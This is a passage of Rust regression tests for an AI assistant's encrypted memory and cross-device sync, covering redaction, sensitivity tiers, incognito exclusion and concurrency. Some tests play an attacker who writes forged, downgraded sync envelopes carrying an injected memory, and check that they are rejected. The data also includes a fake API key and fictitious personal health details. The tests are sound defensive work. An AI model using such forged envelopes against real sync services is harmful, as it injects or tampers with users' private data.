        let vectors = Arc::new(MemoryVectorIndexService::new(db.clone(), None));
        let mgr = Arc::new(CanonicalMemoryManager::new(db.clone(), crypto, vectors));
        let extractor = PreferenceExtractionService::new(mgr.clone());

        let pid = extractor
            .queue_l2_proposal(
                "我叫林晓明，对腰果严重过敏，住在海淀区学院路88号",
                "health",
                "belief",
                "diet.allergy.腰果",
            )
            .unwrap();
        let saved_id = extractor.approve_proposal(&pid).unwrap().unwrap();

        // A3: Immediately after approval, redundant proposal ciphertext & preview are wiped!
        let all_props = db.list_pending_proposals(false).unwrap();
        let approved_prop = all_props.iter().find(|p| p.id == pid).unwrap();
        assert_eq!(approved_prop.status, "approved");
        assert!(approved_prop.ciphertext_blob.is_none());
        assert!(approved_prop.nonce_b64.is_empty());
        assert!(approved_prop.tag_b64.is_empty());
        assert!(approved_prop.proposed_content.is_empty());

        // Add another pending proposal referencing the same memory_key, then forget the active memory
        let pid2 = extractor
            .queue_l2_proposal(
                "我叫林晓明，对腰果极度过敏",
                "health",
                "belief",
                "diet.allergy.腰果",
            )
            .unwrap();
        assert!(db.forget_memory_item(&saved_id, true).unwrap());

        let erased = db.get_memory_by_id(&saved_id).unwrap().unwrap();
        assert_eq!(erased.status, "forgotten");
        assert_eq!(erased.scope_tags, "[]");
        assert!(erased.scene_key.is_empty());
        assert!(erased.ciphertext_blob.is_none());

        let prop2 = db
            .list_pending_proposals(false)
            .unwrap()
            .into_iter()
            .find(|p| p.id == pid2)
            .unwrap();
        assert!(prop2.ciphertext_blob.is_none());
        assert!(prop2.proposed_content.is_empty());

        // Audit logs never record raw L2 plaintext
        assert!(db
            .list_audit_logs(50)
            .unwrap()
            .iter()
            .all(|a| !a.details.contains("林晓明") && !a.details.contains("学院路88号")));
    }

    #[test]
    fn v81_verifier_regressions_conflict_approval_seq0_downgrade_work_mode_l2_and_tier_floor() {
        let dir = tempdir().unwrap();
        let db = Arc::new(AssistantDatabase::open(dir.path()).unwrap());
        let vault = Arc::new(InMemorySecretStore::new());
        let crypto = Arc::new(MemoryCryptoService::new(vault));
        let vectors = Arc::new(MemoryVectorIndexService::new(db.clone(), None));
        let mgr = Arc::new(CanonicalMemoryManager::new(
            db.clone(),
            crypto.clone(),
            vectors,
        ));
        let extractor = PreferenceExtractionService::new(mgr.clone());

        // Fix 2a: Approving a generic-allergy conflict_review proposal commits cleanly without re-queuing
        mgr.add_or_evolve_memory(
            "我对花生严重过敏",
            "health",
            "belief",
            "",
            Some(MemorySensitivityTier::L2SensitivePrivate),
            "user",
            0.95,
            0.95,
        )
        .unwrap()
        .unwrap();
        let queued = mgr
            .add_or_evolve_memory(
                "我有食物过敏史需要小心",
                "health",
                "belief",
                "",
                Some(MemorySensitivityTier::L2SensitivePrivate),
                "user",
                0.9,
                0.9,
            )
            .unwrap();
        assert!(queued.is_none());
        let pending_before = db.list_pending_proposals(true).unwrap();
        assert_eq!(pending_before.len(), 1);
        assert_eq!(pending_before[0].proposal_kind, "conflict_review");
        let committed_id = extractor
            .approve_proposal(&pending_before[0].id)
            .unwrap()
            .expect("Approving conflict_review proposal MUST save memory cleanly!");
        assert!(db.get_memory_by_id(&committed_id).unwrap().is_some());
        assert!(
            db.list_pending_proposals(true).unwrap().is_empty(),
            "Approval MUST NOT spawn a duplicate conflict_review proposal!"
        );

        // Fix 2b: Approving an unkeyed L2 search_summary collision conflict_review proposal commits cleanly
        mgr.add_or_evolve_memory(
            "我在协和医院挂号复诊",
            "health",
            "belief",
            "",
            Some(MemorySensitivityTier::L2SensitivePrivate),
            "user",
            0.9,
            0.9,
        )
        .unwrap()
        .unwrap();
        let l2_collision = mgr
            .add_or_evolve_memory(
                "我在华山医院挂号复诊",
                "health",
                "belief",
                "",
                Some(MemorySensitivityTier::L2SensitivePrivate),
                "user",
                0.9,
                0.9,
            )
            .unwrap();
        assert!(l2_collision.is_none());
        let pending_l2 = db.list_pending_proposals(true).unwrap();
        assert_eq!(pending_l2.len(), 1);
        let committed_l2_id = extractor
            .approve_proposal(&pending_l2[0].id)
            .unwrap()
            .expect("Approving unkeyed L2 collision proposal MUST commit!");
        assert!(db.get_memory_by_id(&committed_l2_id).unwrap().is_some());
        assert!(db.list_pending_proposals(true).unwrap().is_empty());

        // Fix 4: Work Mode unconditionally blocks mixed-scope ("work" + L2) memories
        let mixed_l2 = mgr
            .add_or_evolve_memory(
                "工作压力导致血压150/90需要降压药",
                "work",
                "belief",
                "health.work_bp",
                None,
                "user",
                0.95,
                0.9,
            )
            .unwrap()
            .unwrap();
        assert!(mixed_l2.scope_tags.contains("\"work\""));
        assert_eq!(mixed_l2.sensitivity_tier, "L2");
        let work_decision = ContextualIntegrityGate::evaluate(
            &mixed_l2,
            MemoryEgressDestination::LocalOllama,
            Some(&["work".to_string(), "health".to_string()]),
            true,
        );
        assert_eq!(
            work_decision.kind,
            aemeath_core::EgressDecisionKind::Block,
            "Work Mode MUST block mixed-scope work+L2 memories unconditionally!"
        );

        // Fix 5: explicit_tier = Some(L0General) MUST NOT downgrade auto-classified L2 or L3 content!
        let forced_l2 = mgr
            .add_or_evolve_memory(
                "我的血压160/95需要持续监测",
                "health",
                "belief",
                "health.bp_floor",
                Some(MemorySensitivityTier::L0General),
                "user",
                0.9,
                0.8,
            )
            .unwrap()
            .unwrap();
        assert_eq!(forced_l2.sensitivity_tier, "L2");
        assert!(forced_l2.is_encrypted);

        let forced_l3 = mgr
            .add_or_evolve_memory(
                "OpenAI secret key sk-proj-tierfloor1234567890abcdef",
                "work",
                "semantic",
                "work.key_floor",
                Some(MemorySensitivityTier::L0General),
                "user",
                0.9,
                0.8,
            )
            .unwrap();
        assert!(
            forced_l3.is_none(),
            "L3 secret MUST stay isolated in vault even when caller requests Some(L0General)!"
        );

        // Fix 3: Sync seq==0 V1 downgrade AND aad_version==0 E2EE downgrade rejected after last_seq >= 1!
        use base64::Engine as _;
        let sync_dir = tempdir().unwrap();
        let sync_svc = CrossDeviceSyncService::new(mgr.clone());
        let pass = "VerifierDowngradePass#2026!";

        // Peer B exports seq=1 with E2EE + AAD v1
        let db_b = Arc::new(AssistantDatabase::open_in_memory().unwrap());
        let vault_b = Arc::new(InMemorySecretStore::new());
        let crypto_b = Arc::new(MemoryCryptoService::new(vault_b));
        let vec_b = Arc::new(MemoryVectorIndexService::new(db_b.clone(), None));
        let mgr_b = Arc::new(CanonicalMemoryManager::new(db_b.clone(), crypto_b, vec_b));
        mgr_b
            .add_or_evolve_memory(
                "Peer B uses Rust nightly",
                "work",
                "semantic",
                "peerb.rust",
                Some(MemorySensitivityTier::L0General),
                "user",
                0.9,
                0.8,
            )
            .unwrap();
        let sync_b = CrossDeviceSyncService::new(mgr_b);
        sync_b
            .sync_now_with_name(sync_dir.path(), "peer-b", "PeerB", Some(pass))
            .unwrap();

        // Local device A imports peer-b seq=1 -> cursor advances to 1
        let r1 = sync_svc
            .sync_now_with_name(sync_dir.path(), "dev-a", "DevA", Some(pass))
            .unwrap();
        assert_eq!(r1.imported_memories, 1);
        assert_eq!(db.get_sync_peer_cursor("peer-b").unwrap(), 1);

        // Attacker replaces peer-b file with a downgraded V1 seq=0 envelope
        let downgraded_payload = serde_json::json!({
            "memories": [{
                "id": "downgrade-injected-1",
                "category": "work",
                "memoryKey": "peerb.downgrade",
                "content": "Injected via seq=0 downgrade",
                "sensitivityTier": "L0_GENERAL",
                "scopeTagsJson": "[\"work\"]",
                "sceneKey": "work_and_engineering",
                "memoryType": "semantic",
                "confidence": 0.9,
                "importance": 0.8,
                "status": "active",
                "preventRelearn": false,
                "contentHash": "downgrade-hash-1",
                "updatedAtUtc": chrono::Utc::now().to_rfc3339(),
                "revision": 1
            }],
            "reminders": []
        });
        let peer_file = sync_dir.path().join("devices").join("peer-b.jsonl");
        let seq0_env = serde_json::json!({
            "schemaVersion": 1,
            "deviceId": "peer-b",
            "deviceName": "PeerB",
            "exportedAtUtc": chrono::Utc::now().to_rfc3339(),
            "seq": 0,
            "envelopeAadVersion": 0,
            "encrypted": true,
            "payloadJson": "",
            "saltBase64": "AAAAAAAAAAAAAAAAAAAAAA==",
            "nonceBase64": "AAAAAAAAAAAAAAAA",
            "ciphertextBase64": base64::engine::general_purpose::STANDARD.encode(downgraded_payload.to_string()),
            "tagBase64": "AAAAAAAAAAAAAAAAAAAAAA=="
        });
        std::fs::write(&peer_file, format!("{seq0_env}\n")).unwrap();
        let r_seq0 = sync_svc
            .sync_now_with_name(sync_dir.path(), "dev-a", "DevA", Some(pass))
            .unwrap();
        assert_eq!(r_seq0.rejected_replayed_envelopes, 1);
        assert_eq!(r_seq0.imported_memories, 0);
        assert!(db
            .get_memory_by_id("downgrade-injected-1")
            .unwrap()
            .is_none());

        // Attacker tries seq=2 with downgraded envelopeAadVersion=0 while E2EE & last_seq=1
        let aad0_env = serde_json::json!({
            "schemaVersion": 2,
            "deviceId": "peer-b",
            "deviceName": "PeerB",
            "exportedAtUtc": chrono::Utc::now().to_rfc3339(),
            "seq": 2,
            "envelopeAadVersion": 0,
            "encrypted": true,
            "payloadJson": "",
            "saltBase64": "AAAAAAAAAAAAAAAAAAAAAA==",
            "nonceBase64": "AAAAAAAAAAAAAAAA",
            "ciphertextBase64": base64::engine::general_purpose::STANDARD.encode(downgraded_payload.to_string()),
            "tagBase64": "AAAAAAAAAAAAAAAAAAAAAA=="
        });
        std::fs::write(&peer_file, format!("{aad0_env}\n")).unwrap();
        let r_aad0 = sync_svc
            .sync_now_with_name(sync_dir.path(), "dev-a", "DevA", Some(pass))
            .unwrap();
        assert_eq!(r_aad0.rejected_invalid_envelopes, 1);
        assert_eq!(r_aad0.imported_memories, 0);
        assert_eq!(db.get_sync_peer_cursor("peer-b").unwrap(), 1);
    }

    #[test]
    fn v811_p0_07_e2ee_first_packet_rule_rejects_seq0_and_aad0_without_sticking_cursor() {
        use aes_gcm::aead::{AeadInPlace, KeyInit};
        use aes_gcm::{Aes256Gcm, Nonce};
        use base64::engine::general_purpose::STANDARD as B64;
        use base64::Engine;
        use hmac::Hmac;
        use pbkdf2::pbkdf2;
        use sha2::Sha256;

        let dir = tempdir().unwrap();
        let devices = dir.path().join("devices");
        std::fs::create_dir_all(&devices).unwrap();
        let pass = "first-packet-rule-2026";

        let salt = [0x42u8; 16];
        let nonce = [0x24u8; 12];
        let mut key = [0u8; 32];
        let _ = pbkdf2::<Hmac<Sha256>>(pass.as_bytes(), &salt, 100_000, &mut key);
        let cipher = Aes256Gcm::new_from_slice(&key).unwrap();

        let payload = serde_json::json!({
            "memories": [{
                "id": "fp-mem-1",
                "category": "work",
                "content": "Valid Wire v2 memory",
                "sensitivityTier": "L0",
                "status": "active",
                "createdAtUtc": "2026-01-01T00:00:00Z",
                "updatedAtUtc": "2026-06-01T00:00:00Z",
                "validFromUtc": "2026-01-01T00:00:00Z"
            }],
            "reminders": [],
            "threads": [],
            "messages": []
        });

        let write_env = |seq: i64, aad_ver: i32| {
            let mut buf = serde_json::to_vec(&payload).unwrap();
            let aad = if aad_ver >= 1 {
                build_envelope_aad("peer-fp", 2, seq, true)
            } else {
                Vec::new()
            };
            let tag = cipher
                .encrypt_in_place_detached(Nonce::from_slice(&nonce), &aad, &mut buf)
                .unwrap();
            let env = serde_json::json!({
                "schemaVersion": 2,
                "deviceId": "peer-fp",
                "deviceName": "PeerFP",
                "exportedAtUtc": "2026-06-01T00:00:00Z",
                "seq": seq,
                "envelopeAadVersion": aad_ver,
                "encrypted": true,
                "payloadJson": "",
                "saltBase64": B64.encode(salt),
                "nonceBase64": B64.encode(nonce),
                "ciphertextBase64": B64.encode(&buf),
                "tagBase64": B64.encode(tag)
            });
            std::fs::write(devices.join("peer-fp.jsonl"), format!("{env}\n")).unwrap();
        };

        let mgr = make_manager();
        let sync = CrossDeviceSyncService::new(mgr.clone());

        // Case 1: first packet (last_seq==0) with seq=0 & aad_version=0 -> REJECTED
        write_env(0, 0);
        let r1 = sync.sync_now(dir.path(), "local-dev", Some(pass)).unwrap();
        assert_eq!(r1.rejected_invalid_envelopes, 1);
        assert_eq!(r1.imported_memories, 0);
        assert_eq!(mgr.db().get_sync_peer_cursor("peer-fp").unwrap(), 0);

        // Case 2: first packet with seq=1 & aad_version=0 -> REJECTED
        write_env(1, 0);
        let r2 = sync.sync_now(dir.path(), "local-dev", Some(pass)).unwrap();
        assert_eq!(r2.rejected_invalid_envelopes, 1);
        assert_eq!(r2.imported_memories, 0);
        assert_eq!(mgr.db().get_sync_peer_cursor("peer-fp").unwrap(), 0);

        // Case 3: first packet with seq=0 & aad_version=1 -> REJECTED
        write_env(0, 1);
        let r3 = sync.sync_now(dir.path(), "local-dev", Some(pass)).unwrap();
        assert_eq!(r3.rejected_invalid_envelopes, 1);
        assert_eq!(r3.imported_memories, 0);
        assert_eq!(mgr.db().get_sync_peer_cursor("peer-fp").unwrap(), 0);

        // Case 4: valid first packet (seq=1, aad_version=1) -> ACCEPTED & cursor advances cleanly to 1!
        write_env(1, 1);
        let r4 = sync.sync_now(dir.path(), "local-dev", Some(pass)).unwrap();
        assert_eq!(r4.rejected_invalid_envelopes, 0);
        assert_eq!(r4.imported_memories, 1);
        assert_eq!(mgr.db().get_sync_peer_cursor("peer-fp").unwrap(), 1);
    }

    #[test]
    fn v811_p0_06_sync_p1_threads_messages_incognito_superseded_timestamps_and_plain_l0_reminders()
    {
        let dir_plain = tempdir().unwrap();
        let dir_e2ee = tempdir().unwrap();
        let pass = "sync-p1-threads-2026";

        let mgr_a = make_manager();
        let db_a = mgr_a.db();

        // Seed superseded L0 -> active L0 with distinct createdAtUtc / validFromUtc vs updatedAtUtc
        let orig_created = "2026-01-15T08:00:00Z";
        let orig_valid_from = "2026-01-16T09:00:00Z";
        let later_updated = "2026-06-20T12:00:00Z";
        let active_m = CanonicalMemoryItem {
            id: "sync-active-1".into(),
            category: "work".into(),
            memory_key: "stack.compiler".into(),
            content: "Workspace uses Rust 1.100".into(),
            sensitivity_tier: "L0".into(),
            scope_tags: r#"["work"]"#.into(),
            status: "active".into(),
            created_at_utc: orig_created.into(),
            updated_at_utc: later_updated.into(),
            valid_from_utc: orig_valid_from.into(),
            revision: 2,
            ..Default::default()
        };
        let superseded_m = CanonicalMemoryItem {
            id: "sync-superseded-1".into(),
            category: "work".into(),
            memory_key: "stack.compiler".into(),
            content: "Workspace uses Rust 1.82".into(),
            sensitivity_tier: "L0".into(),
            scope_tags: r#"["work"]"#.into(),
            status: "superseded".into(),
            superseded_by_id: "sync-active-1".into(),
            created_at_utc: orig_created.into(),
            updated_at_utc: later_updated.into(),
            valid_from_utc: orig_valid_from.into(),
            valid_until_utc: Some(later_updated.into()),
            invalidated_at_utc: Some(later_updated.into()),
            revision: 2,
            ..Default::default()
        };
        db_a.upsert_memory_item(&superseded_m).unwrap();
        db_a.upsert_memory_item(&active_m).unwrap();

        // Seed 3 reminders: L0 work (plain-ok), L1 coffee (plain-blocked), L2 medical/salary (plain-blocked)
        db_a.upsert_reminder(&aemeath_core::Reminder {
            id: "rem-l0".into(),
            title: "Team architecture review".into(),
            notes: "Prepare benchmark report".into(),
            due_at_utc: "2026-07-01T10:00:00Z".into(),
            recurrence: String::new(),
            status: "pending".into(),
            snoozed_until_utc: None,
            source: "manual".into(),
            created_at_utc: orig_created.into(),
            updated_at_utc: later_updated.into(),
        })
        .unwrap();
        db_a.upsert_reminder(&aemeath_core::Reminder {
            id: "rem-l1".into(),
            title: "买冰美式咖啡".into(),
            notes: "喜欢喝拿铁".into(),
            due_at_utc: "2026-07-01T11:00:00Z".into(),
            recurrence: String::new(),
            status: "pending".into(),
            snoozed_until_utc: None,
            source: "manual".into(),
            created_at_utc: orig_created.into(),
            updated_at_utc: later_updated.into(),
        })
        .unwrap();
        db_a.upsert_reminder(&aemeath_core::Reminder {
            id: "rem-l2".into(),
            title: "去协和医院复查血压".into(),
            notes: "月薪 35000 报销".into(),
            due_at_utc: "2026-07-01T12:00:00Z".into(),
            recurrence: String::new(),
            status: "pending".into(),
            snoozed_until_utc: None,
            source: "manual".into(),
            created_at_utc: orig_created.into(),
            updated_at_utc: later_updated.into(),
        })
        .unwrap();

        // Seed threads:
        // 1) Normal thread with 2 messages (one written while toggled incognito, then toggled off!)
        db_a.upsert_thread(&aemeath_core::ConversationThread {
            id: "th-normal".into(),
            title: "Rust Planning".into(),
            is_pinned: true,
            is_incognito: true,
            created_at_utc: orig_created.into(),
            updated_at_utc: later_updated.into(),
        })
        .unwrap();
        db_a.append_message(&aemeath_core::ConversationMessage {
            id: "msg-toggled-incog".into(),
            thread_id: "th-normal".into(),
            role: "user".into(),
            content: "Secret message written while incognito was ON".into(),
            llm_safe_content: "Secret message written while incognito was ON".into(),
            is_incognito: false, // stamped to true by thread state!
            evidence_tainted: Some(false),
            provider_label: "User".into(),
            latency_ms: 0,
            citations_json: "[]".into(),
            created_at_utc: "2026-06-20T12:00:01Z".into(),
        })
        .unwrap();
        db_a.set_thread_incognito("th-normal", false).unwrap();
        db_a.append_message(&aemeath_core::ConversationMessage {
            id: "msg-public-1".into(),
            thread_id: "th-normal".into(),
            role: "user".into(),
            content: "How is Rust performance?".into(),
            llm_safe_content: "How is Rust performance?".into(),
            is_incognito: false,
            evidence_tainted: Some(false),
            provider_label: "User".into(),
            latency_ms: 0,
            citations_json: "[]".into(),
            created_at_utc: "2026-06-20T12:01:00Z".into(),
        })
        .unwrap();
        db_a.append_message(&aemeath_core::ConversationMessage {
            id: "msg-public-2".into(),
            thread_id: "th-normal".into(),
            role: "assistant".into(),
            content: "Cold boot is ~25ms.".into(),
            llm_safe_content: "Cold boot is ~25ms.".into(),
            is_incognito: false,
            evidence_tainted: Some(false),
            provider_label: "Local".into(),
            latency_ms: 15,
            citations_json: "[]".into(),
            created_at_utc: "2026-06-20T12:01:05Z".into(),
        })
        .unwrap();

        // 2) Active incognito thread (MUST NEVER be exported even in E2EE)
        db_a.upsert_thread(&aemeath_core::ConversationThread {
            id: "th-incognito".into(),
            title: "Private".into(),
            is_pinned: false,
            is_incognito: true,
            created_at_utc: orig_created.into(),
            updated_at_utc: later_updated.into(),
        })
        .unwrap();
        db_a.append_message(&aemeath_core::ConversationMessage {
            id: "msg-incog-only".into(),
            thread_id: "th-incognito".into(),
            role: "user".into(),
            content: "Never sync this incognito thread".into(),
            llm_safe_content: "Never sync this incognito thread".into(),
            is_incognito: false,
            evidence_tainted: Some(false),
            provider_label: "User".into(),
            latency_ms: 0,
            citations_json: "[]".into(),
            created_at_utc: "2026-06-20T12:02:00Z".into(),
        })
        .unwrap();

        // Plain export: ZERO threads, ZERO messages, ONLY L0 reminder (`rem-l0`)!
        let sync_a = CrossDeviceSyncService::new(mgr_a.clone());
        let plain_rep = sync_a
            .sync_now(dir_plain.path(), "dev-a-plain", None)
            .unwrap();
        assert_eq!(plain_rep.exported_threads, 0);
        assert_eq!(plain_rep.exported_messages, 0);
        assert_eq!(plain_rep.exported_reminders, 1);
        let plain_raw =
            std::fs::read_to_string(dir_plain.path().join("devices").join("dev-a-plain.jsonl"))
                .unwrap();
        assert!(plain_raw.contains("rem-l0"));
        assert!(!plain_raw.contains("rem-l1"));
        assert!(!plain_raw.contains("rem-l2"));
        assert!(!plain_raw.contains("th-normal"));
        assert!(!plain_raw.contains("msg-public-1"));
        assert!(plain_raw.contains("supersededById"));

        // E2EE export -> import on Device B
        let e2ee_rep_a = sync_a
            .sync_now(dir_e2ee.path(), "dev-a-e2ee", Some(pass))
            .unwrap();
        assert_eq!(e2ee_rep_a.exported_threads, 1);
        assert_eq!(e2ee_rep_a.exported_messages, 2);
        assert_eq!(e2ee_rep_a.exported_reminders, 3);

        let mgr_b = make_manager();
        let sync_b = CrossDeviceSyncService::new(mgr_b.clone());
        let e2ee_rep_b = sync_b
            .sync_now(dir_e2ee.path(), "dev-b-e2ee", Some(pass))
            .unwrap();
        assert_eq!(e2ee_rep_b.imported_memories, 2);
        assert_eq!(e2ee_rep_b.imported_reminders, 3);
        assert_eq!(e2ee_rep_b.imported_threads, 1);
        assert_eq!(e2ee_rep_b.imported_messages, 2);

        // Verify supersededById + createdAtUtc + validFromUtc preserved (NEVER overwritten with updatedAtUtc!)
        let imp_sup = mgr_b
            .db()
            .get_memory_by_id("sync-superseded-1")
            .unwrap()
            .unwrap();
        assert_eq!(imp_sup.status, "superseded");
        assert_eq!(imp_sup.superseded_by_id, "sync-active-1");
        assert_eq!(imp_sup.created_at_utc, orig_created);
        assert_eq!(imp_sup.valid_from_utc, orig_valid_from);
        assert_eq!(imp_sup.updated_at_utc, later_updated);
        assert_ne!(imp_sup.created_at_utc, imp_sup.updated_at_utc);

        let imp_act = mgr_b
            .db()
            .get_memory_by_id("sync-active-1")
            .unwrap()
            .unwrap();
        assert_eq!(imp_act.created_at_utc, orig_created);
        assert_eq!(imp_act.valid_from_utc, orig_valid_from);

        // Verify threads + messages on Device B: incognito thread AND toggled-off incognito msg ABSENT!
        assert!(mgr_b.db().get_thread("th-incognito").unwrap().is_none());
        let imp_th = mgr_b.db().get_thread("th-normal").unwrap().unwrap();
        assert_eq!(imp_th.title, "Rust Planning");
        assert!(imp_th.is_pinned);
        assert!(!imp_th.is_incognito);
        let imp_msgs = mgr_b.db().list_messages("th-normal").unwrap();
        assert_eq!(imp_msgs.len(), 2);
        assert!(imp_msgs.iter().all(|m| m.id != "msg-toggled-incog"));
        assert!(imp_msgs.iter().any(|m| m.id == "msg-public-1"));
        assert!(imp_msgs.iter().any(|m| m.id == "msg-public-2"));
    }

    #[test]
    fn v811_p1_atomic_supersede_aborts_on_zero_rows_and_concurrent_double_supersede_leaves_one_active(
    ) {
        use std::sync::{Arc, Barrier};
        use std::thread;

        let dir = tempdir().unwrap();
        let db = Arc::new(AssistantDatabase::open(dir.path()).unwrap());
        let now = chrono::Utc::now().to_rfc3339();

        // Part A: Explicit concurrent double-supersede of the SAME predecessor row ->
        // exactly ONE succeeds and inserts; the loser sees 0 rows retired and ABORTS (no insert)!
        let original = CanonicalMemoryItem {
            id: "slot-v1".into(),
            category: "finance".into(),
            memory_key: "finance.monthly_budget".into(),
            content: "Monthly budget is 3000 RMB".into(),
            status: "active".into(),
            created_at_utc: now.clone(),
            updated_at_utc: now.clone(),
            valid_from_utc: now.clone(),
            ..Default::default()
        };
        db.upsert_memory_item(&original).unwrap();

        let barrier = Arc::new(Barrier::new(2));
        let mut handles = Vec::new();
        for idx in 0..2 {
            let db_c = Arc::clone(&db);
            let bar_c = Arc::clone(&barrier);
            let ts = now.clone();
            handles.push(thread::spawn(move || {
                let candidate = CanonicalMemoryItem {
                    id: format!("slot-v2-competitor-{idx}"),
                    category: "finance".into(),
                    memory_key: "finance.monthly_budget".into(),
                    content: format!("Monthly budget is {}000 RMB", 4 + idx),
                    status: "active".into(),
                    created_at_utc: ts.clone(),
                    updated_at_utc: ts.clone(),
                    valid_from_utc: ts,
                    ..Default::default()
                };
                bar_c.wait();
                db_c.supersede_and_insert_memory_atomic(&["slot-v1".to_string()], &candidate, false)
            }));
        }

        let results: Vec<bool> = handles
            .into_iter()
            .map(|h| h.join().unwrap().is_ok())
            .collect();
        assert_eq!(
            results.iter().filter(|&&ok| ok).count(),
            1,
            "Exactly ONE concurrent double-supersede must succeed; loser MUST abort without inserting!"
        );
        let active_in_slot: Vec<CanonicalMemoryItem> = db
            .list_memories(true)
            .unwrap()
            .into_iter()
            .filter(|m| m.memory_key == "finance.monthly_budget")
            .collect();
        assert_eq!(
            active_in_slot.len(),
            1,
            "Exactly ONE active row must exist in finance.monthly_budget!"
        );
        let all_in_slot: Vec<CanonicalMemoryItem> = db
            .list_memories(false)
            .unwrap()
            .into_iter()
            .filter(|m| m.memory_key == "finance.monthly_budget")
            .collect();
        assert_eq!(
            all_in_slot.len(),
            2,
            "Aborted competitor MUST NOT have inserted a row (only slot-v1 + 1 winner)!"
        );

        // Part B: 4 concurrent `CanonicalMemoryManager::add_or_evolve_memory` calls on the SAME slot
        // -> slot selection inside IMMEDIATE tx guarantees EXACTLY ONE active row at the end!
        let dir2 = tempdir().unwrap();
        let db2 = Arc::new(AssistantDatabase::open(dir2.path()).unwrap());
        let store2 = Arc::new(InMemorySecretStore::new());
        let crypto2 = Arc::new(MemoryCryptoService::new(store2));
        let vectors2 = Arc::new(MemoryVectorIndexService::new(db2.clone(), None));
        let mgr2 = Arc::new(CanonicalMemoryManager::new(db2.clone(), crypto2, vectors2));

        let bar4 = Arc::new(Barrier::new(4));
        let mut h4 = Vec::new();
        for idx in 0..4 {
            let mgr_c = Arc::clone(&mgr2);
            let b_c = Arc::clone(&bar4);
            h4.push(thread::spawn(move || {
                b_c.wait();
                mgr_c
                    .add_or_evolve_memory(
                        &format!("My monthly budget is {}000 RMB", 5 + idx),
                        "finance",
                        "belief",
                        "finance.monthly_budget",
                        None,
                        "user_explicit",
                        0.95,
                        0.9,
                    )
                    .unwrap()
            }));
        }
        for h in h4 {
            assert!(h.join().unwrap().is_some());
        }
        let active_after_4: Vec<CanonicalMemoryItem> = db2
            .list_memories(true)
            .unwrap()
            .into_iter()
            .filter(|m| m.memory_key == "finance.monthly_budget")
            .collect();
        assert_eq!(
            active_after_4.len(),
            1,
            "Concurrent add_or_evolve_memory on same slot must leave EXACTLY 1 active row!"
        );
    }

    #[tokio::test]
    async fn v811_p1_vector_queue_no_wildcard_zero_revision_completion_and_guarded_rebuild() {
        let mgr = make_manager();
        let db = mgr.db();
        let now = chrono::Utc::now().to_rfc3339();

        let mut item = CanonicalMemoryItem {
            id: "vq-rev-mem".into(),
            category: "work".into(),
            content: "Vector revision guard test".into(),
            revision: 2,
            status: "active".into(),
            created_at_utc: now.clone(),
            updated_at_utc: now.clone(),
            valid_from_utc: now.clone(),
            ..Default::default()
        };
        db.upsert_memory_item(&item).unwrap();

        // 1. enqueue_vector_index stamps current active revision (2), NEVER 0!
        db.enqueue_vector_index("memory", &item.id).unwrap();
        let jobs = db.list_due_vector_index_jobs(10).unwrap();
        assert_eq!(jobs.len(), 1);
        assert_eq!(jobs[0].target_revision, 2);

        // 2. target_revision=0 is NO LONGER a wildcard!
        let vec_f32 = LocalSemanticHashEmbedder::embed(&item.content);
        let (blob, scale) = VectorMathSq8::quantize_sq8(&vec_f32);
        let rec = aemeath_core::MemoryVectorRecord {
            memory_id: item.id.clone(),
            model: FALLBACK_MODEL_ID.to_string(),
            dimensions: vec_f32.len() as i32,
            vector_blob: blob,
            quantization: "sq8".to_string(),
            scale,
        };
        assert!(
            !db.upsert_memory_vector_if_revision_matches(&rec, 0, false)
                .unwrap(),
            "target_revision=0 must NEVER act as a wildcard!"
        );
        assert_eq!(db.count_memory_vectors().unwrap(), 0);

        // 3. Stale rev=1 completion MUST NOT delete the newer rev=2 queue row!
        assert!(!db
            .upsert_memory_vector_if_revision_matches(&rec, 1, true)
            .unwrap());
        let jobs_after_stale = db.list_due_vector_index_jobs(10).unwrap();
        assert_eq!(
            jobs_after_stale.len(),
            1,
            "Completing stale rev=1 MUST NOT delete rev=2 queue row!"
        );
        assert_eq!(jobs_after_stale[0].target_revision, 2);

        // Also direct complete_vector_index_job with rev=1 leaves rev=2 intact
        assert!(!db.complete_vector_index_job("memory", &item.id, 1).unwrap());
        assert_eq!(db.list_due_vector_index_jobs(10).unwrap().len(), 1);

        // Matching rev=2 succeeds and deletes rev=2 queue row!
        assert!(db
            .upsert_memory_vector_if_revision_matches(&rec, 2, true)
            .unwrap());
        assert_eq!(db.count_memory_vectors().unwrap(), 1);
        assert!(db.list_due_vector_index_jobs(10).unwrap().is_empty());

        // 4. Full rebuild batch write guarded by `status='active' AND revision`:
        // snapshot two active items, forget one BEFORE batch write -> forgotten vector NEVER resurrected!
        let keep_item = CanonicalMemoryItem {
            id: "vq-keep".into(),
            category: "work".into(),
            content: "Active memory kept during rebuild".into(),
            revision: 1,
            status: "active".into(),
            created_at_utc: now.clone(),
            updated_at_utc: now.clone(),
            valid_from_utc: now,
            ..Default::default()
        };
        db.upsert_memory_item(&keep_item).unwrap();

        // Snapshot before concurrent forget
        let snapshot_batch = vec![
            (rec.clone(), item.revision),
            (
                aemeath_core::MemoryVectorRecord {
                    memory_id: keep_item.id.clone(),
                    model: FALLBACK_MODEL_ID.to_string(),
                    dimensions: rec.dimensions,
                    vector_blob: rec.vector_blob.clone(),
                    quantization: "sq8".to_string(),
                    scale: rec.scale,
                },
                keep_item.revision,
            ),
        ];

        // Concurrent forget happens before rebuild commits its batch
        db.forget_memory_item(&item.id, true).unwrap();
        let written = db
            .upsert_memory_vectors_if_revision_matches(&snapshot_batch)
            .unwrap();
        assert_eq!(written, 1);

        let all_vecs = db.list_memory_vectors_by_model(FALLBACK_MODEL_ID).unwrap();
        assert!(all_vecs.iter().all(|v| v.memory_id != item.id));
        assert!(all_vecs.iter().any(|v| v.memory_id == keep_item.id));
        // Double-check raw memory_vectors table has zero rows for forgotten item
        let raw_count: i64 = db
            .with_read_conn(|c| {
                c.query_row(
                    "SELECT COUNT(*) FROM memory_vectors WHERE memory_id = ?1",
                    rusqlite::params![item.id],
                    |r| r.get(0),
                )
                .map_err(Into::into)
            })
            .unwrap();
        assert_eq!(
            raw_count, 0,
            "Guarded full rebuild MUST NOT resurrect vectors for concurrently forgotten memories!"
        );

        // Bump keep_item to revision=3 and verify stale rev=1 snapshot is also skipped
        item.id = keep_item.id.clone();
        let mut bumped = keep_item;
        bumped.revision = 3;
        db.upsert_memory_item(&bumped).unwrap();
        db.delete_memory_vectors(&bumped.id).unwrap();
        let written_stale = db
            .upsert_memory_vectors_if_revision_matches(&snapshot_batch)
            .unwrap();
        assert_eq!(written_stale, 0);
    }

    #[test]
    fn v811_p0_01_unitless_salary_budget_redaction_and_safe_thread_title() {
        let mut map = PseudonymMap::default();
